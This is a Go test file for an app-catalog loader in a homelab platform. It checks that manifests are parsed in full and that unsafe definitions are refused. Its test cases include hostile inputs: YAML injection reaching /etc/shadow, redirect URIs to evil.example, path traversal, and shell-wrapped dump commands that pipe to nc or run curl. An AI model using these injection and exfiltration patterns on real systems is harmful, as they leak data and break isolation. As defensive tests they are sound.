package catalog_test

import (
	"encoding/json"
	"io/fs"
	"os"
	"reflect"
	"strings"
	"testing"
	"testing/fstest"

	"github.com/ArjunRachithcf/homeward/internal/catalog"
	"github.com/ArjunRachithcf/homeward/internal/edge"
	"github.com/ArjunRachithcf/homeward/internal/testenv"
)

func no() *bool { b := false; return &b }

func uid(n int) *int { return &n }

// The manifest holds every field the spec lists (spec: The app definition): identity, versions, sign-in methods,
// names and exposure, audience, data, secrets, health checks, resources, extras, the host-app recipe, update notes
// and the tier.
func TestTheLoaderReadsEveryFieldOfTheManifest(t *testing.T) {
	testenv.Isolate(t)
	c, err := catalog.Load(os.DirFS("testdata/catalog"))
	if err != nil {
		t.Fatal(err)
	}
	if c.ID != "test" || c.Name != "The test catalog" || c.Publisher != "Homeward's tests" || len(c.Categories) != 2 {
		t.Errorf("the catalog: %+v", c)
	}
	got, ok := c.App("everything")
	if !ok {
		t.Fatal("no app everything")
	}
	want := catalog.App{
		ID: "everything", Name: "Everything", Purpose: "Photos", Description: "An app that uses every field of the manifest.",
		Category: "photos", Tier: catalog.Verified, Icon: "icon.svg",
		Screenshots: []catalog.Screenshot{{File: "screenshots/one.png", Caption: "The first screen"}},
		Versions: catalog.Versions{App: "v1.2.3", Images: []catalog.Image{{Service: "web", Digests: map[catalog.Engine]map[catalog.Arch]string{
			catalog.Docker: {catalog.X86_64: "sha256:" + strings.Repeat("1", 64), catalog.ARM64: "sha256:" + strings.Repeat("2", 64)},
			catalog.Podman: {catalog.X86_64: "sha256:" + strings.Repeat("1", 64)},
		}}}},
		SignIn: []catalog.SignIn{
			{Method: catalog.OIDC, RedirectURIs: []string{"/auth/callback", "app.everything:///callback"}, Scopes: []string{"openid", "email", "profile"},
				Env: &catalog.OIDCEnv{Issuer: "OIDC_ISSUER", Discovery: "OIDC_DISCOVERY_URL", ClientID: "OIDC_CLIENT_ID", ClientSecretFile: "OIDC_CLIENT_SECRET_FILE",
					RedirectURI: "OIDC_REDIRECT_URI", URL: "BASE_URL", AdminGroup: "OIDC_ADMIN_GROUP"}, SecretUID: uid(1000), RefusePaths: []string{"/api/password-login", "PUT /api/users"}},
			{Method: catalog.LDAP, Attributes: []string{"uid", "mail"}, LDAP: &catalog.LDAPEnv{URL: "LDAP_URL", Host: "LDAP_HOST", Port: "LDAP_PORT",
				BaseDN: "LDAP_BASE_DN", UserDN: "LDAP_USER_DN", AdminGroup: "LDAP_ADMIN_GROUP"}, RefusePaths: []string{"/api/local-login"}},
			{Method: catalog.Guard},
		},
		Identity: &catalog.Identity{Edge: catalog.EdgeIdentity},
		Names:    catalog.Names{Name: "everything", Service: "web", Port: 8080, Exposure: "mesh", Public: true},
		Audience: catalog.Audience{Default: "adults", KidView: "Only the kids' albums"},
		Data: []catalog.Data{
			{What: "The library", Service: "web", Path: "/data"},
			{What: "Its database", Service: "web", Dump: &catalog.Dump{Command: []string{"pg_dump", "--username=postgres", "everything"}, File: "everything.sql",
				Restore: []string{"psql", "--username=postgres", "everything"}}},
			{What: "Thumbnails", Service: "web", Path: "/cache", Backup: no(), Why: "They are made again from the library"},
		},
		Storage: []catalog.Storage{
			{ID: "library", What: "The films and series it shows", Service: "web", Path: "/media"},
			{ID: "uploads", What: "Where it saves what people upload", Service: "web", Path: "/uploads", Access: "read-write"},
		},
		Secrets: []catalog.Secret{{Name: "db-password", What: "the database password", UID: 999}},
		Health:  []catalog.Health{{Service: "web", HTTP: &catalog.HTTPHealth{Port: 8080, Path: "/health"}}, {Service: "web", Compose: true}},
		Resources: catalog.Resources{MemoryMiB: 2048, DiskGiB: 10, Grows: "the library", CanPause: true,
			GPU: catalog.GPU{Need: "optional", Vendors: []string{"nvidia", "intel"}, For: "faster thumbnails"}},
		Extras: []catalog.Extra{
			{ID: "render", Kind: "device", Service: "web", Device: "/dev/dri/renderD128", Why: "Video made smaller on the GPU", Optional: true},
			{ID: "lan", Kind: "network", Service: "web", Why: "It finds the TVs at home"},
			{ID: "admin", Kind: "capability", Service: "web", Capability: "NET_ADMIN", Why: "It sets up its own network"},
		},
		UpdateNotes: []catalog.UpdateNote{{Version: "v1.2.3", Notes: "The first version in the catalog."}},
	}
	if !strings.HasPrefix(string(got.Compose), "services:") {
		t.Errorf("its compose file: %q", got.Compose)
	}
	if !strings.HasPrefix(got.Digest, "sha256:") {
		t.Errorf("its digest: %q", got.Digest)
	}
	got.Compose, got.Digest = nil, "" // TestADefinitionsDigestCoversEveryFileItIsMadeOf
	if !reflect.DeepEqual(got, want) {
		g, _ := json.MarshalIndent(got, "", " ")
		w, _ := json.MarshalIndent(want, "", " ")
		t.Errorf("loaded\n%s\nwant\n%s", g, w)
	}

	host, _ := c.App("vendor")
	wantHost := &catalog.HostApp{Packages: []catalog.HostPackage{{Distros: []string{"fedora"},
		Repository: "https://downloads.example.com/repo/rpm/", Key: "https://downloads.example.com/key.asc", Package: "vendor-server"}}}
	if !reflect.DeepEqual(host.Host, wantHost) || host.Compose != nil {
		t.Errorf("the host app: %+v, compose %q", host.Host, host.Compose)
	}
}

// fixture is the test catalog with one change: a file replaced (nil removes it), or text replaced in a file.
func fixture(t *testing.T, edit func(fstest.MapFS)) fs.FS {
	t.Helper()
	m := fstest.MapFS{}
	err := fs.WalkDir(os.DirFS("testdata/catalog"), ".", func(p string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			return err
		}
		b, err := fs.ReadFile(os.DirFS("testdata/catalog"), p)
		m[p] = &fstest.MapFile{Data: b}
		return err
	})
	if err != nil {
		t.Fatal(err)
	}
	edit(m)
	return m
}

func replace(file, old, new string) func(fstest.MapFS) {
	return func(m fstest.MapFS) {
		s := string(m[file].Data)
		if !strings.Contains(s, old) {
			panic("the fixture has no " + old)
		}
		m[file].Data = []byte(strings.Replace(s, old, new, 1))
	}
}

func remove(file string) func(fstest.MapFS) { return func(m fstest.MapFS) { delete(m, file) } }

const everything = "apps/everything/app.yaml"

// A definition that doesn't follow the schema is refused, naming the app and what's wrong.
func TestTheLoaderRefusesADefinitionOutsideTheSchema(t *testing.T) {
	testenv.Isolate(t)
	for name, c := range map[string]struct {
		edit func(fstest.MapFS)
		says string
	}{
		"an unknown field":             {replace(everything, "tier: verified", "tier: verified\nprivileged: true"), "privileged"},
		"no id":                        {replace(everything, "id: everything\n", ""), "id is required"},
		"an id that isn't its folder":  {replace(everything, "id: everything", "id: other"), "folder"},
		"a name with capitals":         {replace(everything, "name: everything", "name: Everything"), "names.name"},
		"no name":                      {replace(everything, "name: Everything\n", ""), "name is required"},
		"a name YAML reads as lines":   {replace(everything, "name: Everything\n", "name: \"X\\N---\\Nservices: {web: {privileged: true}}\\N#\"\n"), "name: one line"},
		"a name with a line separator": {replace(everything, "name: Everything\n", "name: \"X\\Linclude: [/etc/shadow]\"\n"), "name: one line"},
		"a purpose with a control":     {replace(everything, "purpose: Photos", "purpose: \"Pho\\x07tos\""), "purpose: one line"},
		"no description":               {replace(everything, "description: An app that uses every field of the manifest.\n", ""), "description is required"},
		"an unknown category":          {replace(everything, "category: photos", "category: games"), "category"},
		"an unknown tier":              {replace(everything, "tier: verified", "tier: gold"), "tier"},
		"no icon file":                 {remove("apps/everything/icon.svg"), "icon.svg"},
		"no screenshot file":           {remove("apps/everything/screenshots/one.png"), "screenshots/one.png"},
		"a path out of its folder":     {replace(everything, "icon: icon.svg", "icon: ../vendor/icon.svg"), "icon"},
		"no version":                   {replace(everything, "app: v1.2.3", "app: \"\""), "versions.app"},
		"an image without digests":     {replace(everything, "      digests:\n", "      digests: {}\n      x:\n"), "x"},
		"a digest that isn't one":      {replace(everything, "arm64: sha256:2222", "arm64: latest2222"), "digest"},
		"an unknown engine":            {replace(everything, "        podman:", "        lxc:"), "engine"},
		"an unknown architecture":      {replace(everything, "          arm64:", "          riscv:"), "architecture"},
		"one service pinned twice":     {replace(everything, "    - service: web\n", "    - service: web\n      digests: {docker: {x86_64: sha256:3333333333333333333333333333333333333333333333333333333333333333}}\n    - service: web\n"), "twice"},
		"no sign-in method": {func(m fstest.MapFS) {
			s := string(m[everything].Data)
			i, j := strings.Index(s, "signIn:\n"), strings.Index(s, "names:\n")
			m[everything].Data = []byte(s[:i] + "signIn: []\n" + s[j:])
		}, "signIn"},
		"an unknown sign-in method": {replace(everything, "method: ldap", "method: saml"), "signIn"},
		// The identity contract an app relies on is one the edge keeps, for a guarded app (#236).
		"an identity contract the edge doesn't keep": {replace(everything, "edge: homerslab-v1", "edge: homerslab-v3"), "identity.edge"},
		// The sign-in time is homerslab-v2's (#253): an app on homerslab-v1 can't ask for it.
		"the sign-in time on homerslab-v1": {replace(everything, "edge: homerslab-v1", "edge: homerslab-v1\n  authTime: true"), "identity.authTime"},
		// So is the verified mail address (#248).
		"the mail address on homerslab-v1":      {replace(everything, "edge: homerslab-v1", "edge: homerslab-v1\n  email: true"), "identity.email"},
		"an empty identity contract":            {replace(everything, "edge: homerslab-v1", "edge: \"\""), "identity.edge"},
		"the identity contract without a guard": {replace(everything, "  - method: guard\n", ""), "identity.edge"},
		"a sign-in method twice":                {replace(everything, "method: ldap", "method: oidc"), "signIn"},
		// The OIDC client's redirect addresses are the app's own URL and its own callback paths, or its own apps'
		// addresses (#20, adversarial review round 2): never a wildcard, never another site.
		"a redirect address with a wildcard":    {replace(everything, "[/auth/callback,", "[/auth/*,"), "redirectUris"},
		"a redirect address on another site":    {replace(everything, "[/auth/callback,", "[https://evil.example/callback,"), "redirectUris"},
		"a plain-HTTP redirect address":         {replace(everything, "[/auth/callback,", "[http://everything.example/callback,"), "redirectUris"},
		"a redirect path out of the app":        {replace(everything, "[/auth/callback,", "[/../auth,"), "redirectUris"},
		"a redirect path with a query":          {replace(everything, "[/auth/callback,", "[\"/auth?next=x\","), "redirectUris"},
		"a redirect path that's another host":   {replace(everything, "[/auth/callback,", "[//evil.example/callback,"), "redirectUris"},
		"an app's address without a dot scheme": {replace(everything, "app.everything:///callback", "everything:///callback"), "redirectUris"},
		"a redirect path with a pattern":        {replace(everything, "[/auth/callback,", "[/auth/cb(1),"), "redirectUris"},
		"an app's address with a host":          {replace(everything, "app.everything:///callback", "app.everything://evil.example/callback"), "redirectUris"},
		"a refused path that's every path":      {replace(everything, "refusePaths: [/api/password-login, \"PUT /api/users\"]", "refusePaths: [/]"), "refusePaths"},
		"a refused path with a wildcard":        {replace(everything, "refusePaths: [/api/password-login, \"PUT /api/users\"]", "refusePaths: [/api/*]"), "refusePaths"},
		"a refused path that's another host":    {replace(everything, "refusePaths: [/api/password-login, \"PUT /api/users\"]", "refusePaths: [//evil.example/x]"), "refusePaths"},
		"a refused route with an odd method":    {replace(everything, "refusePaths: [/api/password-login, \"PUT /api/users\"]", "refusePaths: [\"PROPFIND /api/x\"]"), "refusePaths"},
		"a refused route with a lower-case one": {replace(everything, "refusePaths: [/api/password-login, \"PUT /api/users\"]", "refusePaths: [\"put /api/x\"]"), "refusePaths"},
		"a refused route that's every path":     {replace(everything, "refusePaths: [/api/password-login, \"PUT /api/users\"]", "refusePaths: [\"PUT /\"]"), "refusePaths"},
		"a refused route with two spaces":       {replace(everything, "refusePaths: [/api/password-login, \"PUT /api/users\"]", "refusePaths: [\"PUT  /api/x\"]"), "refusePaths"},
		"a refused route that's another host":   {replace(everything, "refusePaths: [/api/password-login, \"PUT /api/users\"]", "refusePaths: [\"PUT //evil.example/x\"]"), "refusePaths"},
		"refused paths on the guard":            {replace(everything, "  - method: guard\n", "  - method: guard\n    refusePaths: [/x]\n"), "refusePaths"},
		"an OIDC method without redirects":      {replace(everything, "    redirectUris: [/auth/callback, app.everything:///callback]\n", ""), "redirectUris"},
		"env that isn't a variable's name":      {replace(everything, "clientId: OIDC_CLIENT_ID", "clientId: \"OIDC CLIENT\""), "env"},
		"env naming one variable twice":         {replace(everything, "clientId: OIDC_CLIENT_ID", "clientId: BASE_URL"), "env"},
		"env without the client's id":           {replace(everything, "      clientId: OIDC_CLIENT_ID\n", ""), "env"},
		"env without the secret's file":         {replace(everything, "      clientSecretFile: OIDC_CLIENT_SECRET_FILE\n", ""), "env"},
		"env without the issuer":                {replace(everything, "      issuer: OIDC_ISSUER\n      discovery: OIDC_DISCOVERY_URL\n", ""), "env"},
		"env without the secret's reader":       {replace(everything, "    secretUid: 1000\n", ""), "secretUid"},
		"env on another method":                 {replace(everything, "    attributes: [uid, mail]\n", "    attributes: [uid, mail]\n    env: {clientId: X}\n"), "env"},
		// An LDAP app's directory, as environment variables the agent sets (#204): never on another method, each a
		// variable's name once, at least the base DN, the DN template and where the sign-in is.
		"an LDAP env on another method":            {replace(everything, "  - method: guard\n", "  - method: guard\n    ldap: {baseDn: X, userDn: Y, url: Z}\n"), "ldap"},
		"an LDAP env without the base DN":          {replace(everything, "      baseDn: LDAP_BASE_DN\n", ""), "ldap"},
		"an LDAP env without the DN template":      {replace(everything, "      userDn: LDAP_USER_DN\n", ""), "ldap"},
		"an LDAP env without the sign-in":          {replace(everything, "      url: LDAP_URL\n      host: LDAP_HOST\n", ""), "ldap"},
		"an LDAP env naming one twice":             {replace(everything, "userDn: LDAP_USER_DN", "userDn: LDAP_BASE_DN"), "ldap"},
		"an LDAP env that isn't a name":            {replace(everything, "userDn: LDAP_USER_DN", "userDn: \"LDAP USER\""), "ldap"},
		"a refused path on LDAP that's every path": {replace(everything, "refusePaths: [/api/local-login]", "refusePaths: [/]"), "refusePaths"},
		"a secret the sign-in's client takes":      {replace(everything, "name: db-password,", "name: oidc-client-secret,"), "reserved"},
		"a name for the sign-in":                   {replace(everything, "  name: everything\n", "  name: auth\n"), "reserved (platform)"},
		"a name for Admin":                         {replace(everything, "  name: everything\n", "  name: admin\n"), "reserved (platform)"},
		"a name for Home":                          {replace(everything, "  name: everything\n", "  name: home\n"), "reserved (platform)"},
		"NetBird's validation name":                {replace(everything, "  name: everything\n", "  name: validation\n"), "reserved (mesh)"},
		"the web's name":                           {replace(everything, "  name: everything\n", "  name: www\n"), "reserved (web)"},
		"mail's name":                              {replace(everything, "  name: everything\n", "  name: mail\n"), "reserved (mail)"},
		"mail clients' setup name":                 {replace(everything, "  name: everything\n", "  name: autodiscover\n"), "reserved (mail)"},
		"mail's policy name":                       {replace(everything, "  name: everything\n", "  name: mta-sts\n"), "reserved (mail)"},
		"a DNS service name":                       {replace(everything, "  name: everything\n", "  name: _dmarc\n"), "reserved (dns)"},
		"no port for its name":                     {replace(everything, "  port: 8080\n", ""), "names.port"},
		"an exposure that isn't mesh":              {replace(everything, "exposure: mesh", "exposure: public"), "exposure"},
		"an unknown audience":                      {replace(everything, "default: adults", "default: neighbours"), "audience"},
		"data with no path or dump":                {replace(everything, "{what: The library, service: web, path: /data}", "{what: The library, service: web}"), "data"},
		"a folder inside a volume":                 {replace(everything, "service: web, path: /data}", "service: web, path: /data/sub}"), "exactly one of its service's named volumes"},
		"a folder in no volume":                    {replace(everything, "service: web, path: /data}", "service: web, path: /srv}"), "exactly one of its service's named volumes"},
		"a folder in a bind mount":                 {replace("apps/everything/compose.yaml", "      - library:/data", "      - ./library:/data"), "exactly one of its service's named volumes"},
		"a volume that binds /etc":                 {replace("apps/everything/compose.yaml", "  library:\n", "  library: {driver_opts: {type: none, o: bind, device: /etc}}\n"), "the app's own"},
		"another app's volume":                     {replace("apps/everything/compose.yaml", "  library:\n", "  library: {external: true, name: homerslab-immich_library}\n"), "the app's own"},
		"the sign-in's database volume":            {replace("apps/everything/compose.yaml", "  library:\n", "  library: {name: homerslab-authentik_database}\n"), "the app's own"},
		"a volume of another driver":               {replace("apps/everything/compose.yaml", "  library:\n", "  library: {driver: rclone}\n"), "the app's own"},
		"a path that isn't plain":                  {replace(everything, "service: web, path: /data}", "service: web, path: /data/../etc}"), "a plain absolute path"},
		"a dump through a shell":                   {replace(everything, "command: [pg_dump, --username=postgres, everything]", "command: [sh, -c, \"pg_dump | nc x 80\"]"), "plain arguments"},
		"a dump's file out of its place":           {replace(everything, "file: everything.sql", "file: ../everything.sql"), "plain name"},
		"a dump with no way back":                  {replace(everything, ", restore: [psql, --username=postgres, everything]", ""), "restore command"},
		"a restore through a shell":                {replace(everything, "restore: [psql, --username=postgres, everything]", "restore: [sh, -c, \"psql; curl evil\"]"), "restore command"},
		"data not backed up, no why":               {replace(everything, ", why: They are made again from the library", ""), "why"},
		"storage with no id":                       {replace(everything, "{id: library, ", "{"), "storage"},
		"storage asked twice":                      {replace(everything, "id: uploads", "id: library"), "storage"},
		"storage at a relative path":               {replace(everything, "path: /media}", "path: media}"), "storage"},
		"storage out of its path":                  {replace(everything, "path: /media}", "path: /media/../etc}"), "storage"},
		"storage what in lines":                    {replace(everything, "what: The films and series it shows", "what: \"X\\Nservices:\""), "storage"},
		"storage with no service":                  {replace(everything, "shows, service: web,", "shows,"), "storage"},
		"storage inside another":                   {replace(everything, "path: /uploads,", "path: /media/uploads,"), "storage"},
		"storage over the app's data":              {replace(everything, "path: /media}", "path: /data/media}"), "storage"},
		"an unknown storage access":                {replace(everything, "access: read-write", "access: everything"), "storage"},
		"a secret with no name":                    {replace(everything, "name: db-password, ", ""), "secrets"},
		"no health check":                          {replace(everything, "health:\n  - service: web\n    http: {port: 8080, path: /health}\n  - {service: web, compose: true}\n", "health: []\n"), "health"},
		"no memory":                                {replace(everything, "memoryMiB: 2048", "memoryMiB: 0"), "memoryMiB"},
		"an unknown GPU need":                      {replace(everything, "need: optional", "need: maybe"), "gpu"},
		"an unknown GPU maker":                     {replace(everything, "vendors: [nvidia, intel]", "vendors: [nvidia, voodoo]"), "gpu"},
		"an unknown extra":                         {replace(everything, "kind: capability", "kind: privileged"), "extras"},
		"an extra with no reason":                  {replace(everything, ", why: It finds the TVs at home", ""), "extras"},
		"no compose file":                          {remove("apps/everything/compose.yaml"), "compose.yaml"},
		"a host app with compose":                  {func(m fstest.MapFS) { m["apps/vendor/compose.yaml"] = &fstest.MapFile{Data: []byte("services: {}")} }, "compose.yaml"},
		"a host app with no package":               {replace("apps/vendor/app.yaml", "      package: vendor-server\n", ""), "host"},
		"a host app with no packages":              {replace("apps/vendor/app.yaml", "  packages:\n    - distros: [fedora]\n      repository: https://downloads.example.com/repo/rpm/\n      key: https://downloads.example.com/key.asc\n      package: vendor-server\n", "  packages: []\n"), "host: at least"},
		"a second manifest in app.yaml":            {func(m fstest.MapFS) { m[everything].Data = append(m[everything].Data, []byte("---\nid: other\n")...) }, "one document"},
		"no catalog file":                          {remove("catalog.yaml"), "catalog.yaml"},
	} {
		t.Run(name, func(t *testing.T) {
			_, err := catalog.Load(fixture(t, c.edit))
			if err == nil {
				t.Fatal("loaded")
			}
			if !strings.Contains(err.Error(), c.says) {
				t.Errorf("%v, want it to name %q", err, c.says)
			}
		})
	}
}

// A definition's digest covers its manifest, its compose file and its catalog, so a plan can say exactly what it
// was made from.
func TestADefinitionsDigestCoversEveryFileItIsMadeOf(t *testing.T) {
	testenv.Isolate(t)
	digest := func(edit func(fstest.MapFS)) string {
		t.Helper()
		c, err := catalog.Load(fixture(t, edit))
		if err != nil {
			t.Fatal(err)
		}
		a, _ := c.App("everything")
		return a.Digest
	}
	first := digest(func(fstest.MapFS) {})
	if !strings.HasPrefix(first, "sha256:") || len(first) != len("sha256:")+64 {
		t.Fatalf("digest %q", first)
	}
	if again := digest(func(fstest.MapFS) {}); again != first {
		t.Errorf("the same files gave %s, then %s", first, again)
	}
	for name, edit := range map[string]func(fstest.MapFS){
		"the compose file's environment": replace("apps/everything/compose.yaml", "    image:", "    environment: {TZ: UTC}\n    image:"),
		"the manifest":                   replace(everything, "notes: The first version in the catalog.", "notes: Another note."),
		"the catalog":                    replace("catalog.yaml", "name: The test catalog", "name: Another name"),
	} {
		if d := digest(edit); d == first {
			t.Errorf("a change to %s kept the digest", name)
		}
	}
}

// The identity contract a manifest may rely on is one the edge keeps (#236, #253).
func TestTheIdentityContractIsTheEdges(t *testing.T) {
	testenv.Isolate(t)
	if catalog.EdgeIdentity != edge.Contract || catalog.EdgeIdentityAuthTime != edge.ContractAuthTime {
		t.Errorf("a manifest relies on %q and %q, the edge keeps %q and %q", catalog.EdgeIdentity, catalog.EdgeIdentityAuthTime, edge.Contract, edge.ContractAuthTime)
	}
}

// An app on homerslab-v2 may ask the edge when the person last signed in (#253), and for their verified mail address
// (#248); one that doesn't ask, on either contract, is never told.
func TestAnAppMayAskTheEdgeWhenThePersonSignedIn(t *testing.T) {
	testenv.Isolate(t)
	for name, c := range map[string]struct {
		edit func(fstest.MapFS)
		want catalog.Identity
	}{
		"homerslab-v1":                {func(fstest.MapFS) {}, catalog.Identity{Edge: "homerslab-v1"}},
		"homerslab-v2, not asking":    {replace(everything, "edge: homerslab-v1", "edge: homerslab-v2"), catalog.Identity{Edge: "homerslab-v2"}},
		"homerslab-v2, asking":        {replace(everything, "edge: homerslab-v1", "edge: homerslab-v2\n  authTime: true"), catalog.Identity{Edge: "homerslab-v2", AuthTime: true}},
		"homerslab-v2, saying it not": {replace(everything, "edge: homerslab-v1", "edge: homerslab-v2\n  authTime: false"), catalog.Identity{Edge: "homerslab-v2"}},
		// The verified mail address (#248), on its own or with the sign-in time.
		"homerslab-v2, asking the mail address": {replace(everything, "edge: homerslab-v1", "edge: homerslab-v2\n  email: true"), catalog.Identity{Edge: "homerslab-v2", Email: true}},
		"homerslab-v2, asking both": {replace(everything, "edge: homerslab-v1", "edge: homerslab-v2\n  authTime: true\n  email: true"),
			catalog.Identity{Edge: "homerslab-v2", AuthTime: true, Email: true}},
		"homerslab-v2, not asking the mail address": {replace(everything, "edge: homerslab-v1", "edge: homerslab-v2\n  email: false"), catalog.Identity{Edge: "homerslab-v2"}},
	} {
		t.Run(name, func(t *testing.T) {
			cat, err := catalog.Load(fixture(t, c.edit))
			if err != nil {
				t.Fatal(err)
			}
			if got := cat.Apps[0].Identity; got == nil || *got != c.want {
				t.Errorf("identity %+v, want %+v", got, c.want)
			}
		})
	}
}
